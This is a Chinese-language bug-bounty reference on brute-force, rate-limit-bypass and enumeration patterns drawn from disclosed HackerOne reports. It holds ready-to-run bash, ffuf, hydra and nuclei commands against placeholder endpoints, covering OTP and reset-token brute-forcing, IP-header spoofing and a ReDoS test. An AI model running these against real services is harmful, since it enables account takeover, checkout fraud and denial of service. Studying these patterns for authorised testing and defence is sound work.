> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/disclosed-reports/hunt-brute-force.md](../../disclosed-reports/hunt-brute-force.md)

# 已公开披露报告：暴力破解 / 速率限制 / 枚举

模式库基于 33 份公开漏洞赏金报告构建。

---

## 模式 1：OTP 暴力破解 → 2FA 绕过 → 完整 ATO（严重，$8,000）

**项目：** 私有（HackerOne）
**端点：** `POST /api/v2/auth/verify-otp`

**测试（尝试 100 次后无锁定）：**

```bash
for CODE in $(seq -f "%06g" 0 100); do
  RESP=$(curl -s -X POST https://target.com/api/v2/auth/verify-otp \
    -H "Cookie: pre_auth_session=SESSION" \
    -H "Content-Type: application/json" \
    -d "{\"otp\": \"$CODE\"}" \
    -o /dev/null -w "%{http_code}")
  [ "$RESP" = "200" ] && echo "VALID: $CODE"
  [ "$RESP" = "429" ] && { echo "Rate limited at $CODE"; break; }
done
# Result: 100 attempts, no 429, no lockout
```

**PoC 说明：** 报告只需 100 次尝试，足以证明没有速率限制。在 PoC 期间不要暴力尝试到 999999。

**影响：** 完整 2FA 绕过 → 任何第一因素也遭泄露的账户均可被 ATO。

---

## 模式 2：短密码重置令牌 → ATO（严重，$6,500）

**观察：** 重置令牌是 4 位数字（`0000-9999` = 10,000 种组合）

**测试：**

```bash
for TOKEN in $(seq -f "%04g" 0 9999); do
  RESP=$(curl -s "https://target.com/reset?token=$TOKEN&email=test@own-account.com" \
    -o /dev/null -w "%{http_code}")
  [ "$RESP" = "200" ] && echo "VALID TOKEN: $TOKEN"
  [ "$RESP" = "429" ] && { echo "Rate limited at $TOKEN"; break; }
done
```

**另需检查：** 无过期时间的令牌 → 暴力破解窗口不受限制。

---

## 模式 3：通过响应差异枚举用户名（低危，$300）

**登录端点响应：**

- 有效用户名：`{"error": "Invalid password"}`
- 无效用户名：`{"error": "User not found"}`

**密码重置：**

- 有效邮箱：`{"message": "Password reset email sent"}`
- 无效邮箱：`{"message": "No account found with this email"}`

**影响：** 确认账户是否存在 → 可利用泄露数据实施定向撞库。

---

## 模式 4：通过 X-Forwarded-For 绕过速率限制（中危，$1,200）

**已实施的速率限制：** 每个 IP 每分钟 10 次尝试。

**绕过：**

```bash
for i in $(seq 1 1000); do
  FAKE_IP="10.$(( RANDOM % 256 )).$(( RANDOM % 256 )).$(( RANDOM % 256 ))"
  curl -s -X POST https://target.com/api/login \
    -H "X-Forwarded-For: $FAKE_IP" \
    -H "X-Real-IP: $FAKE_IP" \
    -H "Content-Type: application/json" \
    -d "{\"email\": \"admin@target.com\", \"password\": \"test$i\"}" \
    -o /dev/null -w "%{http_code}\n"
done
```

**根本原因：** 速率限制器从 X-Forwarded-For 读取客户端 IP 而未做校验。攻击者轮换虚拟 IP。

---

## 模式 5：优惠码暴力破解 → 100% 折扣（中危，$2,000）

**端点：** `POST /api/checkout/apply-coupon`
**优惠码验证无速率限制：**

```bash
ffuf -u https://target.com/api/checkout/apply-coupon \
  -X POST \
  -H "Content-Type: application/json" \
  -H "Cookie: session=SESSION" \
  -d '{"coupon": "FUZZ"}' \
  -w <(cat ~/wordlists/coupon-patterns.txt) \
  -mc 200
```

**发现：** `FREE100` → 任意订单 100% 折扣。

---

## 模式 6：注册邮箱枚举（低危，$200）

**端点：** `POST /api/register`
**已存在邮箱的响应：** `{"error": "This email is already registered"}`
**新邮箱的响应：** `{"success": true}`

**影响：** 可将任意邮箱地址与用户数据库进行校验。

---

## 模式 7：搜索中的 ReDoS（中危，$1,500）

**端点：** `GET /api/search?q=`
搜索处理程序中的**易受攻击正则**：`^([a-zA-Z0-9]+)+$`

```bash
# Catastrophic backtracking test
for LEN in 10 20 30 40 50; do
  INPUT=$(python3 -c "print('a'*$LEN + '!')")
  TIME=$(curl -s -o /dev/null -w "%{time_total}" \
    "https://target.com/api/search?q=$INPUT")
  echo "Length $LEN: ${TIME}s"
done
# 10: 0.08s | 20: 0.31s | 30: 1.24s | 40: 5.9s | 50: timeout
```

**影响：** 单个含 50 字符输入的请求即可耗尽 CPU 30 秒以上 → DoS。

---

## 工具参考

```bash
# ffuf OTP brute
ffuf -u https://target.com/api/verify-otp \
  -X POST -H "Content-Type: application/json" \
  -H "Cookie: session=SESSION" \
  -d '{"otp": "FUZZ"}' \
  -w <(seq -f "%06g" 0 100) \
  -mc 200

# hydra login brute
hydra -l admin@target.com -P /usr/share/wordlists/rockyou.txt target.com \
  http-post-form "/api/login:email=^USER^&password=^PASS^:invalid"

# nuclei rate-limit
nuclei -u https://target.com -t brute-force/ -severity medium,high,critical
```

### 短代码 / 令牌无速率限制（邀请码、OTP、恢复码）

- **来源：** 促销/邀请码无任何保护可被暴力破解（<https://hackerone.com/reports/125505>，$5,000）；一个恢复码可通过对 SMS 暴力尝试破解，因为客户端未限制尝试次数（<https://hackerone.com/reports/743545>）。
- **模式形态：** 短数字/字母数字秘密（邀请码、OTP、SMS 恢复码、优惠券）在服务端验证时没有尝试次数限制、锁定或指数退避。密钥空间（常为 10^4–10^6）可在数分钟内穷尽。
- **关键技巧：** 计算密钥空间和观测到的请求速率；如果错误尝试几十次后仍未触发锁定/退避，即可暴力破解。留意仅在客户端生效（移动应用）而 API 未强制执行的限制。
- **为何重要：** 直接触及 OTP/恢复流程 → ATO；低成本、高收益的速率限制类别。

### 撞库 / 未限流的认证端点

- **来源：** 有记录针对未限流认证的撞库攻击（<https://hackerone.com/reports/1007689>）；可暴力破解进入管理后台（<https://hackerone.com/reports/128114>，$1,000）。
- **模式形态：** 登录/认证端点（包括管理后台和旧式 `basic-auth` 接口）缺少速率限制、CAPTCHA 或异常检测，可大规模撞库和暴力破解密码。
- **关键技巧：** 测试认证端点及其变体（API 登录、移动端端点、管理子域）在 N 次失败后是否缺少锁定/CAPTCHA。通过侦察发现的旧式/管理子域常是未限流目标。
- **为何重要：** 撞库是现实中最常见的 ATO 载体；可与 `hunt-source-leak`/泄露语料库发现项配合获取凭据列表。

### 账户创建 / 滥用端点无速率限制

- **来源：** 账户创建端点缺少速率限制，导致可自动化滥用（<https://hackerone.com/reports/2915502>）。
- **模式形态：** 账户创建、消息发送或资源开通端点缺少速率限制，导致大规模垃圾信息、资源耗尽或枚举。
- **关键技巧：** 编写脚本调用创建/滥用端点并确认无限流。区分真正的安全缺口（导致枚举/滥用）与单纯的加固细节；将其关联到具体影响。
- **为何重要：** 单独看属较低等级，但可促成枚举与滥用利用链；常是更大发现项的入口。

### 更多已公开披露报告（此类）

以下额外的高价值公开披露报告体现了上述模式；如需完整技术请阅读原始来源。

- <https://hackerone.com/reports/127844>：$0
